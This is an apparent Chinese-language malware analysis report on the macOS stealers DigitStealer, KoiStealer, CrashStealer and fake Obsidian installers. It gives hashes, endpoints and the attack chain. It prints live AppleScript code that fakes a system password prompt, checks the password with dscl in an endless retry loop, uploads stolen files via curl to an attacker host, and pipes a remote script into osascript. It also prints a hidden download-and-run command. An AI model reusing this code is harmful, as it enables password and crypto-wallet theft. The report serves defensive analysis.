# [事件] DigitStealer与KoiStealer及CrashStealer仿冒系统与开发工具窃取macOS密码及硬件钱包

* **攻击类型**：macOS 密码框诱导（Credential Phishing）与信息窃密木马（Infostealer）· 仿冒开发者辅助工具（`VisualStudioHelper`）、科研知识库软件（`Obsidian`）、系统崩溃报告进程（`com.apple.crashreporter`）及 macOS 原生 `osascript` 系统密码对话框，结合 `dscl` 本地实时验密与输错无限重试循环、钥匙串/浏览器/加密钱包窃密及 Cloudflare Pages 托管 Ledger 硬件钱包调包脚本。
* **活跃时间与地区**：2024 年 9 月（`2024-09-09` 捕获同日双版本 `Obsidian` 仿冒 DMG）至 2025–2026 年新兴 macOS 窃密器集群活跃；高度聚焦软件开发者、科研人员及加密货币与硬件钱包持有者群体（本地实样来自 Objective-See 与 MalwareBazaar 归档，未披露具体受害地域分布与涉案总金额）。
* **涉事软件与样本**：
  * **恶意家族**：`DigitStealer`、`KoiStealer`、`CrashStealer`、`Obsidian-Phishing-DMG`
  * **伪装载体与仿冒标识**：
    * `DigitStealer`：`DigitStealer.zip`（839,135 字节，含 `1ststage.scpt`、`2stage.js`、`3stage.js`、`4stage.js`、`DynamicLake.dmg`、`installerScript`、`launchAgentInstaller` 等 9 项成员）；以系统原生提示图标弹出单按钮密码框，并从远端加载 Ledger 硬件钱包调包脚本。
    * `KoiStealer`：伪装微软开发辅助工具 `VisualStudioHelper`（Universal Fat Mach-O，支持 `x86_64` 与 `arm64`，`5,636,672` 字节；注：旧归档与早期元数据曾记 2.8 MB 及 Ad-Hoc 标识 `update_agent-902af8874c22a5b7`，实测落盘 Mach-O 无嵌入代码签名证书）。
    * `CrashStealer`：在 Apple Silicon 机型上直接伪造 `com.apple.crashreporter` 系统崩溃报告进程窃取浏览器凭据。
    * `Obsidian-Phishing-DMG`：同日并行投放的仿冒知识库安装包 `Obsidian_v.1.7.malware.dmg`（`4,270,094` 字节）与虚构超前大版本号 `Obsidian_v.2.10.dmg`（`5,032,880` 字节），均为 UDIF/zlib 压缩 DMG（解压后均约 `3,602,432` 字节），内含 `osascript` 弹窗脚本及 3 个 ad-hoc 签名 Mach-O（`signing_id` 分别为 `setup-55554944205ceac0c2213458a409379d8ea22334` 与 `setup-55554944906ab095050839c585d128ec81692f81`，`certs=[]`）。
  * **C2 与多阶段托管端点（已 defang）**：
    * Cloudflare Pages 托管 Ledger 调包脚本：`hxxps://67e5143a9ca7d2240c137ef80f2641d6[.]pages[.]dev/32f763b45cec3531f39b5365edf2c97e[.]aspx`
    * `DigitStealer` 凭据与窃密打包回传：`hxxps://goldenticketsshop[.]com/api/credentials`、`hxxps://goldenticketsshop[.]com/api/grabber`、`hxxps://goldenticketsshop[.]com/api/log`
    * `KoiStealer` 二进制内远程取载指令：`hxxps://site[.]com/zsh`
  * **关联 SHA-256 哈希与样本总库路径**：
    * `DigitStealer`（`1ststage.scpt`，`8,478` 字节）：`498d271d695e424bfd7f9ad1ead187ef0ac62fa8908c6e1f239db495371ff237`（总库：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/DigitStealer_498d271d695e_DigitStealer.zip`；`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/DigitStealer_498d271d695e424b.scpt`）
    * `KoiStealer`（`VisualStudioHelper`）：`adde2970b40634e91b9ef8520f8e50eaa7901a65f9230e65d7995ac1a47700ef`（总库：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/KoiStealer_adde2970b406_KoiStealer.zip`；`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/KoiStealer_adde2970b40634e9.bin`）
    * `Obsidian_v.2.10.dmg`：`46ed397a3907971ffdf3111ec78c23022e5f6037b409404af30acd5865a02670`（总库：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/Obsidian-Phishing-DMG_46ed397a3907_46ed397a3907971ffdf3111ec78c23022e5f6037b409404af30acd5865a02670.zip`；`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/Obsidian-Phishing-DMG_46ed397a3907971f.dmg`）
    * `Obsidian_v.1.7.malware.dmg`：`2d52d65e91ead764be7e9c4e1bb5e97d4becbcb0f2314c445c18a6bb24b91de4`（总库：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/Obsidian-Phishing-DMG_2d52d65e91ea_2d52d65e91ead764be7e9c4e1bb5e97d4becbcb0f2314c445c18a6bb24b91de4.zip`；`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/Obsidian-Phishing-DMG_2d52d65e91ead764.dmg`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：仿冒开发工具、科研软件与系统进程投毒分发

* **行为序列与强迫交互**：
  1. **双版本并行投毒知识库软件（`Obsidian-Phishing-DMG`，2024-09-09）**：攻击者瞄准科研、安全与研发人员广泛使用的本地知识库软件 Obsidian，通过搜索广告与克隆下载站同日并行投放两款未公证 DMG 诱饵：一是以贴近当时最新版的 `Obsidian_v.1.7.malware.dmg`（4.27 MB）伪装常规更新；二是以虚构的超前大版本号 `Obsidian_v.2.10.dmg`（5.03 MB）制造“抢先升级”诱惑。挂载镜像后，DMG 内置经典 `.background` 拖拽背景图（`has_bg_image=true`），引导受害者将应用拖入 `Applications` 文件夹。
  2. **仿冒开发者辅助工具与系统进程（`KoiStealer` / `CrashStealer`）**：`KoiStealer` 直接将可执行文件命名为 `VisualStudioHelper`（Universal Fat Mach-O 同时适配 Intel x86_64 与 Apple Silicon arm64），诱导开发人员以开发工具组件或终端命令方式运行；`CrashStealer` 则在 Apple Silicon 设备上直接伪造苹果系统崩溃报告进程标识 `com.apple.crashreporter` 掩护运行。
  3. **多阶段脚本打包投递（`DigitStealer`）**：`DigitStealer` 以 `1ststage.scpt` AppleScript 脚本作为首阶段入口，内嵌完整多阶段 C2 与 Ledger 钱包调包脚本地址，并通过诱导 `osascript` 运行启动窃密链。
* **真实诱骗原话 / 界面文案**：

> **【仿冒软件分发载体文件名与版本诱饵】**
> * 常规版本诱饵镜像：`Obsidian_v.1.7.malware.dmg`
> * 虚构超前大版本诱饵镜像：`Obsidian_v.2.10.dmg`
> * 开发辅助工具伪装可执行文件名：`VisualStudioHelper`
> * Apple Silicon 伪装系统进程标识：`com.apple.crashreporter`

#### 阶段 2：绕过 Gatekeeper 与原生弹窗身份伪装

* **行为序列与强迫交互**：
  1. `Obsidian` 仿冒 DMG 内嵌 Mach-O 仅采用 ad-hoc 临时签名（无苹果开发者证书与公证信息），`KoiStealer` 实测 `VisualStudioHelper` 完全未签名（`signed=false`），需受害者按引导右键“仍要打开”或通过终端执行 `curl` 管道脚本绕过 macOS Gatekeeper 拦截。
  2. `DigitStealer` 的 `1ststage.scpt` 启动后不展示任何第三方应用界面，先通过 `short user name of (system info)` 获取当前登录用户名，并利用 `osascript` 的 `display dialog ... with icon note` 借系统原生模态框与注意图标外观伪装为 macOS 系统级认证提示，消除受害者戒心。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段独立的文字引导页内容（绕过 Gatekeeper 依赖外部克隆下载页或右键打开引导）。

#### 阶段 3：原生隐藏密码框弹出与 `dscl` 本地实时验密死循环

* **行为序列与强迫交互**：
  1. **`DigitStealer` 首轮无取消单按钮索密与失败重试死循环**：`1ststage.scpt` 首先弹出仅有单一 `"OK"` 按钮（无 `"Cancel"` 取消键）的隐藏回显密码输入框（`default answer "" with hidden answer buttons {"OK"} default button "OK"`），提示输入系统密码继续。
  2. 当受害者输入密码并确认后，脚本立即调用 `/usr/bin/dscl /Local/Default -authonly` 针对当前用户名实时校验口令真伪。若输入错误或校验失败，脚本先把错误尝试记录上传至 `/api/credentials`（`wrong=` 字段），随即进入 `repeat` 无限循环重新弹窗，提示密码错误并要求重输，直至 `dscl` 返回成功（`doneFlag` 置为 `true`）才退出循环。
  3. **`Obsidian-Phishing-DMG` 与 `KoiStealer` 同构原生弹窗**：`Obsidian_v.1.7.malware.dmg` 与 `Obsidian_v.2.10.dmg` 在内层 Mach-O 中均通过 `_system` 与 `_popen` 管道调用 `osascript -e 'display dialog ...'`，静态可提取到 `"Please enter"` 窗口字符串；`KoiStealer` 二进制明文同样检出 `osascript` `display dialog` / `text returned` 及 `check_valid_pass` 验密逻辑（具体提示正文在编译期加密剥离）。
* **真实诱骗原话 / 界面文案**：

> **【`DigitStealer`（`498d271d_1ststage.scpt`）实测原生密码弹窗逐字原文】**
> * 首轮无取消单按钮弹窗正文：`"Please enter your password to continue:"`（请输入您的密码以继续：）
> * 首轮按钮：`OK`（无取消按钮）
> * 验密失败重试弹窗正文：`"Incorrect password. Please try again:"`（密码不正确。请重试：）
> * 重试弹窗按钮：`Cancel`（取消） / `OK`（确定）
>
> **【`Obsidian-Phishing-DMG`（`46ed397a` / `2d52d65e`）静态抽取截断前缀】**
> * 弹窗提示前缀：`"Please enter"`（完整正文在静态抽取中被截断）

#### 阶段 4：窃取系统密码、钥匙串、浏览器与加密钱包，并投递 Ledger 调包脚本

* **行为序列与强迫交互**：
  1. **开机密码与硬件指纹外传**：一旦 `dscl` 验密通过，`DigitStealer` 立即通过 `system_profiler SPHardwareDataType` 生成机器 `hwid`，读取 `/tmp/wid.txt` 末行作为 `wid`，将真实用户名与明文开机密码持久化写入 `$HOME/.<hwid>.txt`，并通过 `nohup curl` POST 至 `hxxps://goldenticketsshop[.]com/api/credentials`。
  2. **重置 TCC 授权并扫盘打包**：`1ststage.scpt` 执行 `tccutil reset All`，遍历并复制受害者 `Desktop`、`Documents`、`Downloads` 下小于 `100,000` 字节的文件及 `Apple Notes` 全部笔记正文至 `/tmp/<uuidgen-md5>` 目录，压缩打包后上传至 `hxxps://goldenticketsshop[.]com/api/grabber`，随后删除本地 `/tmp` 暂存文件。
  3. **多阶段 JXA 窃密与 Ledger 硬件钱包调包**：`1ststage.scpt` 末尾在后台无文件落盘执行 `nohup curl -fsSL <ledgerScriptURL> | osascript`，从 Cloudflare Pages（`*.pages[.]dev/*.aspx`）拉取后续脚本；同包解出的 `2stage.js` 实测针对系统钥匙串 `~/Library/Keychains/login.keychain-db`、`Telegram Desktop/tdata`、3 类 OpenVPN 配置、Chrome/Brave/Edge/Arc/Firefox 等 **15 款浏览器**及 `Ledger Live`、`@trezor/suite-desktop`、`Exodus`、`Electrum`、`Binance`、`@tonkeeper` 等 **17 款加密钱包** 目录进行全面收割，并可通过本地替换重签 `Ledger Live` 客户端诱导受害者输入硬件钱包助记词；`Obsidian` DMG 实样亦命中 `keychain`、Safari 容器目录及 MetaMask、Exodus、TronLink、Wasabi 等钱包扩展。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向用户的文字或界面提示（`tccutil`、文件打包与 `curl` 外传均在后台静默执行）。

---

### 真实样本静态逆向与代码对抗特征

1. **`DigitStealer`（`498d271d_1ststage.scpt`，8,478 字节明文 AppleScript）核心对抗与外传代码**：
   * 远程 Cloudflare Pages `.aspx` 载体配置与单按钮 `OK` 隐藏密码框 + `dscl` 无限重试：
     ```applescript
     set ledgerScriptURL to "https://67e5143a9ca7d2240c137ef80f2641d6.pages.dev/32f763b45cec3531f39b5365edf2c97e.aspx"
     set domain to "https://goldenticketsshop.com"
     set promptFirst to "Please enter your password to continue:"
     set promptWrong to "Incorrect password. Please try again:"

     display dialog promptFirst default answer "" with hidden answer buttons {"OK"} default button "OK" with icon note
     set userPassword to text returned of the result
     do shell script "/usr/bin/dscl /Local/Default -authonly " & userName & " " & quoted form of userPassword
     ```
   * 校验通过后的本地凭据留存、TCC 重置、打包上传及无文件管道执行 `ledgerScriptURL`：
     ```applescript
     do shell script "tccutil reset All"
     do shell script "curl " & uploadCurlFlags & " -F 'file=@" & zipPath & "' -F 'hwid=" & hwid & "' -F 'wid=" & wid & "' -F 'user=" & userName & "' " & domain & grabberEndpoint
     do shell script "nohup curl -fsSL " & quoted form of ledgerScriptURL & " | osascript >/dev/null 2>&1 &"
     ```
2. **`DigitStealer` 二阶段 JXA（`226cbbf4_2stage_deob.js`）窃密目标矩阵**：
   * 导入 `ObjC.import("Foundation")` 与 `stdlib`，定位 `~/Library/Keychains/login.keychain-db`、`Telegram Desktop/tdata`、OpenVPN（`OpenVPN Connect/profiles`、`Tunnelblick/Configurations`、`~/.openvpn`）、15 款浏览器（Chrome/Chrome Beta/Chrome Canary/Chrome Dev/Chromium/Brave/Edge/Vivaldi/Opera/OperaGX/Arc/Coccoc/Firefox/Waterfox/Pale Moon）以及 17 款加密钱包（Electrum、Coinomi、Exodus、Atomic、Wasabi、Ledger Live、Monero、Bitcoin、Litecoin、DashCore、Electrum-LTC、Electron-Cash、Guarda、Dogecoin、`@trezor/suite-desktop`、Binance、Tonkeeper），外传端点为 `https://goldenticketsshop.com/api/log`；三阶段 `3stage.js` 进一步采用 RC4 + Base64 字符串数组混淆。
3. **`KoiStealer`（`adde2970_VisualStudioHelper`，5,636,672 字节 Universal Fat Mach-O）**：
   * 魔数 `cafebabe00000002`（x86_64 + arm64 双架构），代码签名实测 `signed=false, adhoc=false, certs=[]`；保留 Rust 特征符号与 `osascript` `display dialog` / `text returned`、`check_valid_pass`、`check_cron_asked`、`grab_folder_name` 字符串，导入 `_posix_spawnp`、`_sysctl`、`_sysctlbyname`、`_CFTimeZoneCopySystem` 并链接 AppKit、IOKit、Security、DiskArbitration；`bin_beh` 检出隐藏下载命令片段 `/Users/$USER/.config && curl -O -s hxxps://site[.]com/zsh && chmod +x zsh && chflags hidden zsh && ./zsh`。
4. **`Obsidian-Phishing-DMG`（`46ed397a` 与 `2d52d65e`）**：
   * 两款同日捕获镜像均为 UDIF/zlib 压缩 DMG（魔数 `78da`），内含 3 个 Mach-O（两份 `x86_64` + 一份 `arm64`，ad-hoc 签名 `signing_id` 分别为 `setup-55554944906ab095050839c585d128ec81692f81` 与 `setup-55554944205ceac0c2213458a409379d8ea22334`，`certs=[]`），导入 `_system` 与 `_popen` 外调 `osascript -e 'di...`，行为字符串同时命中 `keychain`、`com.apple.group` Safari 容器及 MetaMask、Exodus、TronLink、Wasabi、iWallet 等浏览器钱包扩展 ID。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 原归档未附外部网页报道 URL（本档案依据既有事件档案及关联本地在野样本实测逆向整理；其中 `KoiStealer` 归档随附 `readme.txt` 引用关联情报链接 `https://unit42.paloaltonetworks.com/macos-malware-targets-crypto-sector/`）。
* **真实下载样本**：
  * **实样 `DigitStealer`（`1ststage.scpt`）**（来源：`ObjectiveSee_Archive`）
    * 完整 SHA-256：`498d271d695e424bfd7f9ad1ead187ef0ac62fa8908c6e1f239db495371ff237`
    * 样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/DigitStealer_498d271d695e_DigitStealer.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/DigitStealer_498d271d695e424b.scpt`
    * 本地实验库路径：`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\498d271d695e424b\inner_extracted\498d271d_1ststage.scpt`
  * **实样 `KoiStealer`（`VisualStudioHelper`）**（来源：`ObjectiveSee_Archive`）
    * 完整 SHA-256：`adde2970b40634e91b9ef8520f8e50eaa7901a65f9230e65d7995ac1a47700ef`
    * 样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/KoiStealer_adde2970b406_KoiStealer.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/KoiStealer_adde2970b40634e9.bin`
    * 本地实验库路径：`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\adde2970b40634e9\inner_extracted\adde2970_VisualStudioHelper`
  * **实样 `Obsidian-Phishing-DMG`（`Obsidian_v.2.10.dmg`）**（来源：`MalwareBazaar_MacLocal`，首次捕获 `2024-09-09`）
    * 完整 SHA-256：`46ed397a3907971ffdf3111ec78c23022e5f6037b409404af30acd5865a02670`
    * 样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/Obsidian-Phishing-DMG_46ed397a3907_46ed397a3907971ffdf3111ec78c23022e5f6037b409404af30acd5865a02670.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/Obsidian-Phishing-DMG_46ed397a3907971f.dmg`
    * 本地实验库路径：`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\46ed397a3907971f\46ed397a3907971ffdf3111ec78c23022e5f6037b409404af30acd5865a02670.dmg`
  * **实样 `Obsidian-Phishing-DMG`（`Obsidian_v.1.7.malware.dmg`）**（来源：`MalwareBazaar_MacLocal`，首次捕获 `2024-09-09`）
    * 完整 SHA-256：`2d52d65e91ead764be7e9c4e1bb5e97d4becbcb0f2314c445c18a6bb24b91de4`
    * 样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/Obsidian-Phishing-DMG_2d52d65e91ea_2d52d65e91ead764be7e9c4e1bb5e97d4becbcb0f2314c445c18a6bb24b91de4.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/Obsidian-Phishing-DMG_2d52d65e91ead764.dmg`
    * 本地实验库路径：`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\2d52d65e91ead764\2d52d65e91ead764be7e9c4e1bb5e97d4becbcb0f2314c445c18a6bb24b91de4.dmg`
